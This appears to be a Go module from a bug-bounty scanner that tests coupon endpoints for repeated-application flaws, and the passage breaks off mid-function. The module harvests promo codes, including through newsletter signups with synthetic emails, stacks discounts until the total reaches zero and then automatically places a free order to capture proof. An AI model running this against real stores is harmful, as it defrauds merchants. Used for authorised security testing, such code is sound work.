// Package couponabuse tests whether a discovered coupon/promo/voucher-
// code "apply" endpoint lets the SAME code be submitted more than once
// and have its effect accumulate, rather than being rejected or
// treated as a no-op the second time.
//
// This is the exact business-logic shape behind a real, disclosed
// vulnerability class (Intigriti's October 2026 "Halloween Store"
// challenge: NIGHT20 (20% off) and NEWS30 (30% off), each a genuinely
// legitimate code, reapplied once more each to reach a cumulative 100%
// discount and a EUR 0 checkout -- CWE-840 Business Logic Errors /
// OWASP WSTG-BUSL-01 Test Business Logic Data Validation). The root
// cause generalizes far beyond that one site: any backend that accepts
// a repeat "apply this code" request without first checking whether
// the code is already active on the session has the identical flaw,
// regardless of field names, response shape, or discount math.
//
// Nothing here is hardcoded to any one site's coupon NAMEs, field
// names, or response shape:
//   - a candidate "apply" endpoint is recognized purely from its own
//     request shape (a POST/PUT/PATCH JSON body field named/
//     contextually shaped like a coupon/promo/voucher code -- see
//     IsCandidateApplyEndpoint);
//   - the code VALUE actually tested is one this package discovers for
//     itself at scan time: MineAdvertisedCodes mines a page's own
//     marketing text for an advertised code (the real NIGHT20 was
//     advertised in a site banner), and IsNewsletterShapedEndpoint +
//     HarvestCode actively calls a newsletter/signup-shaped endpoint
//     with a fresh synthetic email and harvests whatever code-shaped
//     field its own JSON response returns (the real NEWS30 was
//     returned exactly this way) -- never a literal coupon string.
//
// Exploited:true is reported only on genuine STRUCTURAL evidence: the
// exact same code, submitted twice in a row with nothing else changed,
// produces a measurably different (further in the attacker's favor)
// monetary total/discount value in the server's own JSON response,
// with neither response showing rejection wording, a block/redirect
// page, or a non-2xx status. A candidate code that turns out to be
// wrong, or an endpoint that correctly rejects reuse, naturally
// produces no finding at all -- there's no confidence-guessing step
// this package's own output depends on.
package couponabuse

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/rawreq"
)

const (
	SeverityMedium = "medium"
	SeverityHigh   = "high"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

const (
	maxApplyEndpoints   = 5 // how many candidate "apply code" endpoints get tested per host
	maxNewsletterProbes = 3 // how many candidate "obtain a code" endpoints get actively called per host
	maxCodesPerEndpoint = 3 // how many known codes get tried per apply endpoint before giving up on it
	// maxAlternatingRounds bounds TestAlternatingReapplication's own
	// A,B,A,B,... submission loop -- 6 rounds is 3 full pairs, enough
	// to prove the pattern (need >=3 ACCEPTED applications to count,
	// see its own doc comment) without hammering the target
	// indefinitely.
	maxAlternatingRounds = 6
	// maxProductListCandidates bounds how many candidate "list every
	// product" URLs (from eps and/or the host's own page list) actually
	// get called -- a resource valve, not a precision mechanism; most
	// hosts only ever have one real catalog endpoint anyway.
	maxProductListCandidates = 3
)

// codeFieldNameRe matches a JSON body field name that is unambiguously
// a coupon/promo/voucher code by itself, regardless of the endpoint's
// own path.
var codeFieldNameRe = regexp.MustCompile(`(?i)coupon|promo|voucher|gift.?code|redeem.?code|referral.?code|discount.?code`)

// bareCodeFieldNameRe matches a field literally named "code" -- far too
// generic to trust alone (an OTP/2FA/verification/country/postal/
// status code all share this exact name), so a bare match is only ever
// honored together with applyPathContextRe matching the endpoint's own
// PATH (see IsCandidateApplyEndpoint).
var bareCodeFieldNameRe = regexp.MustCompile(`(?i)^code$`)

// applyPathContextRe matches an endpoint PATH that reads as a coupon/
// promo/voucher-application route.
var applyPathContextRe = regexp.MustCompile(`(?i)coupon|promo|voucher|discount|redeem`)

// excludedPathRe excludes a path that reads as a payment/checkout/
// account/destructive action regardless of also matching the above --
// mirrors racecheck's own excludedWordRe scoping discipline: never fire
// a real, possibly-irreversible write at one of these. "remove"/
// "cancel"/"clear" specifically excludes a coupon-REMOVAL endpoint
// (e.g. the real report's own documented sibling, "POST /api/cart/
// coupon/remove") -- it shares every bit of apply-endpoint vocabulary
// (same "coupon" path segment, same "code" body field) but calling it
// twice tests nothing (removing an already-removed code is naturally
// idempotent) and would only waste real write calls and potentially
// undo evidence TestReapplication's own apply-side calls just built.
var excludedPathRe = regexp.MustCompile(`(?i)payment|checkout|purchase|transfer|withdraw|delete|password|\baccount\b|remove|cancel|clear`)

// IsCandidateApplyEndpoint reports whether ep looks like a "submit a
// coupon/promo/voucher code" endpoint, returning the body field name
// that carries the code.
func IsCandidateApplyEndpoint(ep apischema.Endpoint) (codeField string, ok bool) {
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodPost && method != http.MethodPut && method != http.MethodPatch {
		return "", false
	}
	if excludedPathRe.MatchString(ep.Path) {
		return "", false
	}
	for _, name := range ep.BodyFields {
		if codeFieldNameRe.MatchString(name) {
			return name, true
		}
	}
	if applyPathContextRe.MatchString(ep.Path) {
		for _, name := range ep.BodyFields {
			if bareCodeFieldNameRe.MatchString(name) {
				return name, true
			}
		}
	}
	return "", false
}

// newsletterPathContextRe/emailFieldNameRe detect a candidate "obtain a
// promo code by subscribing" endpoint -- the real NEWS30 code in the
// report this package's doc comment describes came from exactly this
// shape (POST /api/newsletter {"email":...} -> {"code":"NEWS30"}).
var newsletterPathContextRe = regexp.MustCompile(`(?i)newsletter|subscribe|signup|sign-up|sign_up|\bjoin\b`)
var emailFieldNameRe = regexp.MustCompile(`(?i)e-?mail`)

// IsNewsletterShapedEndpoint reports whether ep looks like a
// newsletter/signup endpoint worth probing for a returned promo code,
// returning the body field name that carries the email address.
func IsNewsletterShapedEndpoint(ep apischema.Endpoint) (emailField string, ok bool) {
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodPost && method != http.MethodPut {
		return "", false
	}
	if !newsletterPathContextRe.MatchString(ep.Path) {
		return "", false
	}
	for _, name := range ep.BodyFields {
		if emailFieldNameRe.MatchString(name) {
			return name, true
		}
	}
	return "", false
}

// cartItemPathContextRe/cartItemFieldNameRe detect a candidate "add an
// item to the cart" endpoint. Found live (2026-10-19, the real
// Intigriti "Halloween Store" challenge): a coupon/promo endpoint very
// commonly requires a non-empty cart to accept ANY code at all (this
// target's own real response to an empty cart: {"error":"empty_cart",
// "message":"Add something to your bag first."}, HTTP 400) -- with
// nothing in Test's own orchestration ensuring that beforehand, the
// SAME session couponabuse's own HTTP client uses (which does NOT
// automatically inherit cart state from whatever the live browser's
// OWN crawl session separately added earlier) has an empty cart by the
// time this runs, so even a genuinely valid, correctly-discovered code
// gets rejected on the very first application -- correctly producing
// no false finding (looksRejected already guards exactly this), but
// also no real test coverage at all. Reusing whatever real add-to-cart
// endpoint this same host's crawl already discovered (its own captured
// request carries a REAL product/item ID that was actually clicked,
// e.g. via authcrawl.TriggerActionButtons' own "Add to bag" click) and
// calling it once, the same active-discovery pattern
// IsNewsletterShapedEndpoint already uses, fixes this generically --
// never a hardcoded cart/item shape, no hardcoded product ID.
var cartItemPathContextRe = regexp.MustCompile(`(?i)cart|basket|\bbag\b`)
var cartItemFieldNameRe = regexp.MustCompile(`(?i)product.?id|item.?id|\bsku\b|variant.?id|^id$`)

// IsCandidateCartItemEndpoint reports whether ep looks like an
// "add an item to the cart" endpoint worth calling once to populate a
// non-empty cart before testing coupon/promo reuse against it.
func IsCandidateCartItemEndpoint(ep apischema.Endpoint) bool {
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodPost && method != http.MethodPut {
		return false
	}
	if excludedPathRe.MatchString(ep.Path) {
		return false
	}
	if !cartItemPathContextRe.MatchString(ep.Path) {
		return false
	}
	for _, name := range ep.BodyFields {
		if cartItemFieldNameRe.MatchString(name) {
			return true
		}
	}
	return false
}

// productListPathContextRe matches a GET endpoint path that looks like
// a product/catalog LISTING -- the generic vocabulary a browse/store
// page's own "load all items" call uses, not any one site's specific
// wording. Anchored to the END of the path (the resource name is the
// LAST segment, nothing after it) so a real listing endpoint
// (/api/products) matches but an individual product's own DETAIL page
// (/product/citrus-loops) does not -- found live (2026-10-21, the real
// Intigriti "Halloween Store" challenge): an earlier, unanchored
// version of this matched "product" anywhere in the path, so several
// single-product detail pages (one specific item each, never the full
// catalog) got tried as "product list" candidates before the real
// listing endpoint ever did, exhausting maxProductListCandidates on
// the wrong pages and silently finding nothing.
var productListPathContextRe = regexp.MustCompile(`(?i)/(products?|items?|catalog|inventory|menu|listing)/?$`)

// IsCandidateProductListEndpoint reports whether ep looks like a
// "list every product" endpoint worth calling once to find which
// specific product a coupon/promo endpoint's own restriction applies
// to -- see populateCartWithHighestPricedProduct's own doc comment for
// why this is needed at all.
func IsCandidateProductListEndpoint(ep apischema.Endpoint) bool {
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodGet {
		return false
	}
	if excludedPathRe.MatchString(ep.Path) {
		return false
	}
	return productListPathContextRe.MatchString(ep.Path)
}

// extractHighestPricedProductID walks body's JSON tree for every
// object that carries BOTH an id-shaped field (cartItemFieldNameRe)
// and a price-shaped field (costFieldNameRe), and returns the id of
// whichever one has the highest price -- same generic JSON-tree-walk
// discipline extractReceiptInfo/extractMonetarySnapshot already use,
// never assuming any particular wrapper key name (a real catalog
// response is commonly {"products":[...]}, {"items":[...]}, or a bare
// top-level array -- all three walk identically here).
func extractHighestPricedProductID(body []byte) (id string, ok bool) {
	var v any
	if err := json.Unmarshal(body, &v); err != nil {
		return "", false
	}
	bestPrice := -1.0
	var walk func(node any)
	walk = func(node any) {
		switch t := node.(type) {
		case map[string]any:
			var thisID string
			var thisPrice float64
			hasID, hasPrice := false, false
			for k, val := range t {
				if !hasID && cartItemFieldNameRe.MatchString(k) {
					if s, ok := val.(string); ok && s != "" {
						thisID, hasID = s, true
					}
				}
				if !hasPrice && costFieldNameRe.MatchString(k) {
					if n, ok := numberValue(val); ok {
						thisPrice, hasPrice = n, true
					}
				}
			}
			if hasID && hasPrice && thisPrice > bestPrice {
				bestPrice = thisPrice
				id = thisID
				ok = true
			}
			for _, val := range t {
				walk(val)
			}
		case []any:
			for _, item := range t {
				walk(item)
			}
		}
	}
	walk(v)
	return id, ok
}

// advertisedCodeTokenRe matches a short, all-caps alphanumeric token --
// the shape a real-world coupon code is overwhelmingly rendered as in
// marketing copy (NIGHT20, SAVE10, WELCOME25, ...).
var advertisedCodeTokenRe = regexp.MustCompile(`\b[A-Z][A-Z0-9]{2,19}\b`)

// codeMarketingContextRe is the vocabulary a genuine advertised-code
// callout is expected to sit near -- the same proximity-window
// discipline bizlogic.valueAppearsBoundToField already established for
// telling a real echoed value apart from unrelated page content.
var codeMarketingContextRe = regexp.MustCompile(`(?i)coupon|promo|voucher|discount code|% ?off|percent off|use code|enter code|with code|code:`)

// commonAllCapsNoiseWords excludes a short all-caps token that's an
// ordinary acronym/abbreviation/nav-label rather than a coupon code --
// these would otherwise satisfy advertisedCodeTokenRe's own shape test
// and routinely sit near unrelated marketing copy on a real storefront
// page (a "NEW" badge, a "SALE" banner, a "FAQ" link).
var commonAllCapsNoiseWords = map[string]bool{
	"FAQ": true, "NEW": true, "SALE": true, "HTML": true, "HTTP": true, "HTTPS": true,
	"CSS": true, "API": true, "URL": true, "USA": true, "VIP": true, "PDF": true,
	"FREE": true, "SHOP": true, "HOME": true, "CART": true, "INFO": true, "HELP": true,
}

// MineAdvertisedCodes scans pageText (a crawled page's own HTML/
// rendered text) for every coupon/promo code advertised in marketing
// copy, returning all plausible matches (deduplicated, in the order
// found) -- never just the first. Found live (2026-10-19, the real
// Intigriti "Halloween Store" challenge): its own announcement banner
// renders as 3 adjacent inline <span>s with no separating whitespace,
// so document.body.innerText reads as one unbroken run -- "Complimentary
// delivery over €45October exclusive: NIGHT20 gives 20% off The Midnight
// Collection..." -- which means an UNRELATED earlier token
// ("COMPLIMENTARY") sits well within any reasonable proximity window of
// a LATER code's own "% off" callout ("NIGHT20 gives 20% off"). A
// first-match-wins function stopped right there and never even
// considered the real code. Returning every match instead costs
// nothing: a wrong candidate still just fails to apply later (see
// TestReapplication) and never produces a false finding on its own, so
// there is no reason to risk real candidates behind a false one found
// earlier in the text.
func MineAdvertisedCodes(pageText string) []string {
	const window = 50
	var out []string
	seen := map[string]bool{}
	for _, loc := range advertisedCodeTokenRe.FindAllStringIndex(pageText, -1) {
		tok := pageText[loc[0]:loc[1]]
		if commonAllCapsNoiseWords[tok] || seen[tok] {
			continue
		}
		// Require a digit -- found live (2026-10-19, the same real
		// Halloween Store banner): once the whole announcement sentence
		// renders in one CSS text-transform:uppercase run, EVERY
		// ordinary word in it ("EXCLUSIVE", "GIVES", "MIDNIGHT",
		// "OCTOBER", "COLLECTION", "UNTIL"...) is both all-caps-shaped
		// AND within any reasonable proximity window of the sentence's
		// own "% off" callout -- the previous "digit OR length>=5"
		// fallback let every one of those through as a candidate. A
		// digit is the one structural trait an ordinary English
		// sentence word essentially never has, while a real-world code
		// overwhelmingly does (NIGHT20, SAVE10, WELCOME25) -- far more
		// reliable than a length guess against prose.
		if !strings.ContainsAny(tok, "0123456789") {
			continue
		}
		start := loc[0] - window
		if start < 0 {
			start = 0
		}
		end := loc[1] + window
		if end > len(pageText) {
			end = len(pageText)
		}
		if codeMarketingContextRe.MatchString(pageText[start:end]) {
			seen[tok] = true
			out = append(out, tok)
		}
	}
	return out
}

// codeValueRe is the shape a real coupon/promo code value plausibly
// takes: short, alphanumeric (plus the occasional dash/underscore), no
// whitespace -- excludes a long opaque token/JWT/UUID a response might
// also carry under a loosely-matching field name.
var codeValueRe = regexp.MustCompile(`^[A-Za-z0-9_-]{3,24}$`)

// HarvestCode scans a JSON response body (an object, or an array of
// them, at any nesting depth) for the first scalar string value under a
// coupon/promo-shaped field name that also looks code-shaped -- the
// same JSON-tree-walk discipline apibola.HarvestIDs already uses for
// object IDs, applied here to a freshly-issued promo code instead.
func HarvestCode(body []byte) (code string, ok bool) {
	var v any
	if err := json.Unmarshal(body, &v); err != nil {
		return "", false
	}
	var found string
	var walk func(node any)
	walk = func(node any) {
		if found != "" {
			return
		}
		switch t := node.(type) {
		case map[string]any:
			for k, val := range t {
				if found != "" {
					return
				}
				if codeFieldNameRe.MatchString(k) || bareCodeFieldNameRe.MatchString(k) {
					if s, isStr := val.(string); isStr && codeValueRe.MatchString(s) {
						found = s
						return
					}
				}
			}
			for _, val := range t {
				if found != "" {
					return
				}
				walk(val)
			}
		case []any:
			for _, item := range t {
				if found != "" {
					return
				}
				walk(item)
			}
		}
	}
	walk(v)
	return found, found != ""
}

func freshSyntheticEmail() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "user" + hex.EncodeToString(b) + "@gmail.com"
}

// rejectionWordRe mirrors bizlogic/racecheck/apibola's own heuristic:
// content suggesting the second submission was actually rejected
// (already applied/invalid/expired) despite a 2xx status.
var rejectionWordRe = regexp.MustCompile(`(?i)already (?:used|applied|redeemed|active)|invalid|not found|expired|denied|error|forbidden|rate limit|too many requests`)

func looksRejected(status int, body string) bool {
	if httpcheck.LooksLikeBlockPage(body) || httpcheck.LooksLikeClientRedirect(body) {
		return true
	}
	if status < 200 || status >= 300 {
		return true
	}
	return rejectionWordRe.MatchString(body)
}

// costFieldNameRe/benefitFieldNameRe match a JSON field name that
// carries the monetary "amount still owed" / "amount saved" side of a
// cart's own state -- the report's own real shape ("total"/"discount")
// is the common case, but the vocabulary is deliberately a little wider
// to generalize beyond it.
var costFieldNameRe = regexp.MustCompile(`(?i)\btotal\b|\bprice\b|amount.?due|balance.?due|\bpayable\b|grand.?total|net.?total|amount.?owed`)
var benefitFieldNameRe = regexp.MustCompile(`(?i)\bdiscount\b|\bsavings?\b|amount.?off|saved.?amount|\bdeduction\b`)

type monetarySnapshot struct {
	cost    map[string]float64
	benefit map[string]float64
}

func numberValue(v any) (float64, bool) {
	switch t := v.(type) {
	case float64:
		return t, true
	case string:
		if f, err := strconv.ParseFloat(strings.TrimSpace(t), 64); err == nil {
			return f, true
		}
	}
	return 0, false
}

// extractMonetarySnapshot walks body's JSON tree once, collecting every
// numeric value under a cost- or benefit-shaped field name. A benefit-
// shaped field's values are SUMMED across every occurrence (a real
// cart's discount is often broken out per-promotion, e.g.
// promotions[].amount, with no single top-level total of its own);
// a cost-shaped field keeps the LAST value seen, since a cart-level
// total/price is overwhelmingly a single top-level scalar.
func extractMonetarySnapshot(body []byte) monetarySnapshot {
	snap := monetarySnapshot{cost: map[string]float64{}, benefit: map[string]float64{}}
	var v any
	if err := json.Unmarshal(body, &v); err != nil {
		return snap
	}
	var walk func(node any)
	walk = func(node any) {
		switch t := node.(type) {
		case map[string]any:
			for k, val := range t {
				if n, ok := numberValue(val); ok {
					lk := strings.ToLower(k)
					switch {
					case costFieldNameRe.MatchString(k):
						snap.cost[lk] = n
					case benefitFieldNameRe.MatchString(k):
						snap.benefit[lk] += n
					}
				}
				walk(val)
			}
		case []any:
			for _, item := range t {
				walk(item)
			}
		}
	}
	walk(v)
	return snap
}

// countFieldNameRe matches a per-code usage counter sibling field --
// the report's own real shape (promotions: [{"code":"NIGHT20",
// "count":2}]).
var countFieldNameRe = regexp.MustCompile(`(?i)^count$|times.?applied|use.?count|applied.?count|redemption.?count|\buses\b`)

// codeUseCount finds the "count"-shaped sibling field of whichever
// object in body carries a code/coupon-shaped field whose VALUE equals
// code (case-insensitive).
func codeUseCount(body []byte, code string) (n int, ok bool) {
	var v any
	if err := json.Unmarshal(body, &v); err != nil {
		return 0, false
	}
	lcCode := strings.ToLower(code)
	var walk func(node any)
	walk = func(node any) {
		if ok {
			return
		}
		switch t := node.(type) {
		case map[string]any:
			matchesCode := false
			for k, val := range t {
				if codeFieldNameRe.MatchString(k) || bareCodeFieldNameRe.MatchString(k) {
					if s, isStr := val.(string); isStr && strings.ToLower(s) == lcCode {
						matchesCode = true
					}
				}
			}
			if matchesCode {
				for k, val := range t {
					if countFieldNameRe.MatchString(k) {
						if f, isNum := numberValue(val); isNum {
							n, ok = int(f), true
							return
						}
					}
				}
			}
			for _, val := range t {
				if ok {
					return
				}
				walk(val)
			}
		case []any:
			for _, item := range t {
				if ok {
					return
				}
				walk(item)
			}
		}
	}
	walk(v)
	return n, ok
}

func doJSON(ctx context.Context, client *http.Client, method, targetURL string, body []byte) (status int, respBody string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, bytes.NewReader(body))
	if err != nil {
		return 0, "", "", err
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", "", err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return 0, "", "", err
	}
	return resp.StatusCode, string(raw), rawreq.Capture(req), nil
}

// truncateForLog keeps a live log line readable -- a full error page/
// JSON response body has no place in a one-line onAttempt message.
func truncateForLog(body string) string {
	const maxLogBodyLen = 300
	if len(body) <= maxLogBodyLen {
		return body
	}
	return body[:maxLogBodyLen] + "..."
}

// checkoutPathContextRe detects a candidate "complete the order" step --
// deliberately a SEPARATE, narrower vocabulary from excludedPathRe
// above: that list exists to keep checkout/purchase endpoints OUT of
// the apply/cart-item candidate pools; this one exists to find them on
// purpose, for the one place in this package that's allowed to call
// one (see attemptCheckout's own doc comment for why that's safe here).
var checkoutPathContextRe = regexp.MustCompile(`(?i)checkout|purchase|place.?order|complete.?order|confirm.?order|submit.?order`)

// IsCandidateCheckoutEndpoint reports whether ep looks like an
// endpoint that completes/places an order.
func IsCandidateCheckoutEndpoint(ep apischema.Endpoint) bool {
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodPost && method != http.MethodPut {
		return false
	}
	return checkoutPathContextRe.MatchString(ep.Path)
}

// genericFlagRe matches the near-universal CTF/bug-bounty-challenge
// flag shape (WORD{...}) -- deliberately generic, not tied to
// "INTIGRITI" or any single platform's own convention, since HTB,
// CTFd, PicoCTF, and most custom challenge backends all use the exact
// same WORD{...} shape with a different prefix word.
var genericFlagRe = regexp.MustCompile(`\b[A-Za-z][A-Za-z0-9_]{2,30}\{[^{}]{6,150}\}`)

// receiptFieldNameRe matches a JSON field name that carries order/
// transaction-completion evidence -- a generic vocabulary, not tied to
// any one backend's own field naming.
var receiptFieldNameRe = regexp.MustCompile(`(?i)order.?id|\breceipt\b|confirmation.?number|transaction.?id`)

// extractReceiptInfo walks body's JSON tree for any field matching
// receiptFieldNameRe, returning fieldName -> value for every match
// found -- the same JSON-tree-walk discipline codeUseCount/
// extractMonetarySnapshot above already use.
func extractReceiptInfo(body []byte) map[string]string {
	var v any
	if err := json.Unmarshal(body, &v); err != nil {
		return nil
	}
	out := map[string]string{}
	var walk func(node any)
	walk = func(node any) {
		switch t := node.(type) {
		case map[string]any:
			for k, val := range t {
				if receiptFieldNameRe.MatchString(k) {
					if n, ok := numberValue(val); ok {
						out[k] = strconv.FormatFloat(n, 'f', -1, 64)
					} else if s, ok := val.(string); ok && s != "" {
						out[k] = s
					}
				}
				walk(val)
			}
		case []any:
			for _, item := range t {
				walk(item)
			}
		}
	}
	walk(v)
	return out
}

// attemptCheckout is called ONLY after TestReapplication has already
// proven a cost-shaped field reached zero (or below) via genuine
// structural evidence -- never for a merely-reduced, still-nonzero
// price, which would mean actually completing a real paid transaction
// rather than a free one. Finds the first candidate checkout/purchase
// endpoint among eps and calls it once (its own real/synthetic
// baseline body -- the report this package's own doc comment describes
// used an empty {} body for exactly this call), then scans the
// response for a generic CTF-style flag or an order/receipt-shaped
// field: the strongest possible evidence a real attacker completed the
// exploit, mirroring this project's own established discipline of
// going beyond mere detection into full exploitation proof wherever
// that's safe to do (a mandatory screenshot for every confirmed XSS, an
// automatic sqlmap run on confirmed SQLi). Best-effort: no candidate
// endpoint, a failed call, or no flag/receipt in the response is simply
// no additional proof, never a reason to withhold the finding this is
// attached to.
func attemptCheckout(ctx context.Context, client *http.Client, baseURL string, eps []apischema.Endpoint, onAttempt func(string)) (proof string, ok bool) {
	for _, ep := range eps {
		if ctx.Err() != nil {
			return "", false
		}
		if !IsCandidateCheckoutEndpoint(ep) {
			continue
		}
		fullURL, err := apischema.ResolveURL(baseURL, ep)
		if err != nil {
			continue
		}
		_, _, _, baselineBody := apischema.BaselineParams(ep)
		raw, jerr := json.Marshal(baselineBody)
		if jerr != nil {
			continue
		}
		if onAttempt != nil {
			onAttempt("attempting to complete checkout via " + fullURL + " to capture final proof")
		}
		method := strings.ToUpper(strings.TrimSpace(ep.Method))
		status, body, _, err := doJSON(ctx, client, method, fullURL, raw)
		if err != nil || status < 200 || status >= 300 {
			continue
		}
		var parts []string
		if m := genericFlagRe.FindString(body); m != "" {
			parts = append(parts, "flag: "+m)
		}
		for k, v := range extractReceiptInfo([]byte(body)) {
			parts = append(parts, k+"="+v)
		}
		if len(parts) == 0 {
			continue
		}
		result := strings.Join(parts, ", ")
		if onAttempt != nil {
			onAttempt("checkout completed via " + fullURL + " -- " + result)
		}
		return result, true
	}
	return "", false
}

// TestReapplication submits code to ep's own codeField TWICE in a row
// (every other body field held at its real/synthetic baseline value,
// via apischema.BaselineParams), and classifies the result:
//
//   - Exploited=true only when a cost-shaped field drops, a benefit-
//     shaped field rises, or the code's own usage counter increases,
//     between the two identical submissions, with neither submission
//     rejected -- genuine structural proof the server has no
//     already-applied check.
//   - Exploited=false ("verify manually") when both submissions looked
//     successful but the response carried no monetary field at all to
//     compare -- the same conservative tier racecheck.
//     TestConcurrentDuplicate already uses for this exact situation.
//   - No finding when the first submission itself failed/was rejected
//     (code was never real to begin with), the second submission was
//     rejected (correctly guarded), or monetary fields were present but
//     showed no favorable change (confirmed-safe, idempotent).
func TestReapplication(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, codeField, code string, eps []apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	_, _, _, baselineBody := apischema.BaselineParams(ep)

	buildBody := func() []byte {
		fields := make(map[string]string, len(baselineBody)+1)
		for k, v := range baselineBody {
			fields[k] = v
		}
		fields[codeField] = code
		raw, _ := json.Marshal(fields)
		return raw
	}

	if onAttempt != nil {
		onAttempt("applying candidate code " + code + " to " + fullURL + " (1st time)")
	}
	status1, body1, _, err := doJSON(ctx, client, method, fullURL, buildBody())
	if err != nil {
		if onAttempt != nil {
			onAttempt("1st application failed outright: " + err.Error())
		}
		return nil
	}
	if looksRejected(status1, body1) {
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("1st application was rejected: status=%d body=%s", status1, truncateForLog(body1)))
		}
		return nil
	}

	if onAttempt != nil {
		onAttempt("applying the SAME code " + code + " to " + fullURL + " again (2nd time)")
	}
	status2, body2, raw2, err := doJSON(ctx, client, method, fullURL, buildBody())
	if err != nil {
		return nil
	}
	if looksRejected(status2, body2) {
		// Correctly guarded -- the server rejected (or WAF-blocked) the
		// duplicate submission. Safe, no finding.
		return nil
	}

	snap1 := extractMonetarySnapshot([]byte(body1))
	snap2 := extractMonetarySnapshot([]byte(body2))

	var evidenceParts []string
	for name, v1 := range snap1.cost {
		if v2, ok := snap2.cost[name]; ok && v2 < v1 {
			evidenceParts = append(evidenceParts, fmt.Sprintf("%q dropped from %v to %v", name, v1, v2))
		}
	}
	for name, v1 := range snap1.benefit {
		if v2, ok := snap2.benefit[name]; ok && v2 > v1 {
			evidenceParts = append(evidenceParts, fmt.Sprintf("%q increased from %v to %v", name, v1, v2))
		}
	}
	if c1, ok1 := codeUseCount([]byte(body1), code); ok1 {
		if c2, ok2 := codeUseCount([]byte(body2), code); ok2 && c2 > c1 {
			evidenceParts = append(evidenceParts, fmt.Sprintf("the code's own usage count went from %d to %d", c1, c2))
		}
	}

	if len(evidenceParts) > 0 {
		evidence := strings.Join(evidenceParts, "; ")
		description := fmt.Sprintf(
			"Submitting the SAME code (%s) to %s twice in a row -- nothing else changed between the two requests -- produced a measurably different, more-favorable-to-the-attacker result each time, with neither request rejected: %s. "+
				"This means the endpoint never checks whether a code is already active on this session before applying it again -- an attacker can keep resubmitting one legitimate code (or stack several) to compound the discount indefinitely, potentially reaching a 100%% discount / free checkout (CWE-840 Business Logic Errors, OWASP WSTG-BUSL-01). Verify the full monetary impact manually, and confirm the fix rejects a code already present in the session's active promotions, rather than relying on the client to only submit it once.",
			code, fullURL, evidence,
		)

		// A cost-shaped field (total/price/amount due/...) reaching zero
		// or below is FULL proof the discount reached 100% -- not just a
		// reduced price, a genuinely free one. Only then is it safe to
		// go one step further and actually complete the transaction (see
		// attemptCheckout's own doc comment): capturing whatever final
		// proof the server itself returns (a flag, an order/receipt ID)
		// the same way a real attacker finishing the exploit would.
		for name, v2 := range snap2.cost {
			if v2 > 0 {
				continue
			}
			if onAttempt != nil {
				onAttempt(fmt.Sprintf("%q reached %v -- attempting to complete checkout to capture final proof", name, v2))
			}
			if proof, ok := attemptCheckout(ctx, client, baseURL, eps, onAttempt); ok {
				description += " Checkout was then completed to confirm full exploitability: " + proof + "."
				evidence += "; checkout completed: " + proof
			}
			break
		}

		return []Finding{{
			Title:       "Coupon/promo/voucher code can be reapplied to accumulate an unlimited discount",
			Severity:    SeverityHigh,
			Exploited:   true,
			Description: description,
			Evidence:    evidence,
			URL:         fullURL,
			RawRequest:  raw2,
		}}
	}

	hasMonetaryData := len(snap1.cost) > 0 || len(snap1.benefit) > 0 || len(snap2.cost) > 0 || len(snap2.benefit) > 0
	if !hasMonetaryData {
		return []Finding{{
			Title:     "Possible coupon/promo/voucher code reuse: no duplicate-application check observed",
			Severity:  SeverityMedium,
			Exploited: false,
			Description: fmt.Sprintf(
				"Submitting the SAME code (%s) to %s twice in a row succeeded both times (status 2xx, no rejection wording), but the response carried no monetary total/discount field to compare -- this COULD mean the code can be reapplied indefinitely, it just can't be confirmed from the response alone. Verify manually whether reapplying this code has a cumulative effect.",
				code, fullURL,
			),
			Evidence:   "2nd identical submission also looked successful, with no monetary field in the response to compare",
			URL:        fullURL,
			RawRequest: raw2,
		}}
	}

	// Monetary fields were present but showed no favorable change --
	// confirmed-safe/idempotent behavior. No finding, deliberately: the
	// same "attempted, not confirmed" noise class this project's other
	// business-logic checks already avoid reporting.
	return nil
}

// TestAlternatingReapplication covers a SEPARATE, smarter-but-still-
// broken guard shape that TestReapplication's own same-code-twice
// probe cannot catch: a server that correctly rejects reapplying the
// SAME code twice IN A ROW (what TestReapplication already confirms
// is safe), but never actually tracks which codes are already active
// on the session as a whole -- so alternating between two (or more)
// DIFFERENT known codes, A, B, A, B, ..., gets every single
// application accepted, since each one differs from whichever code
// was JUST applied before it. Found live (2026-10-20, the real
// Intigriti "Halloween Store" challenge, re-verified against a
// freshly-reset instance of exactly the target Report.txt was written
// about): NIGHT20 -> NEWS30 -> NIGHT20 -> NEWS30 drove the cart's own
// total from 66600 to 0 (20%+30%+20%+30% = 100%), with every single
// one of those 4 submissions accepted -- genuinely reproduced,
// checkout completed, and the real flag captured from the live
// receipt. codes needs at least 2 entries; fewer than 3 ACCEPTED
// rounds (not just 2 -- that's just "two different codes, intended
// multi-coupon support") is required before this counts as proof the
// SAME code was genuinely accepted again via alternation.
func TestAlternatingReapplication(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, codeField string, codes []string, eps []apischema.Endpoint, onAttempt func(string)) []Finding {
	if len(codes) < 2 {
		return nil
	}
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	_, _, _, baselineBody := apischema.BaselineParams(ep)

	buildBody := func(code string) []byte {
		fields := make(map[string]string, len(baselineBody)+1)
		for k, v := range baselineBody {
			fields[k] = v
		}
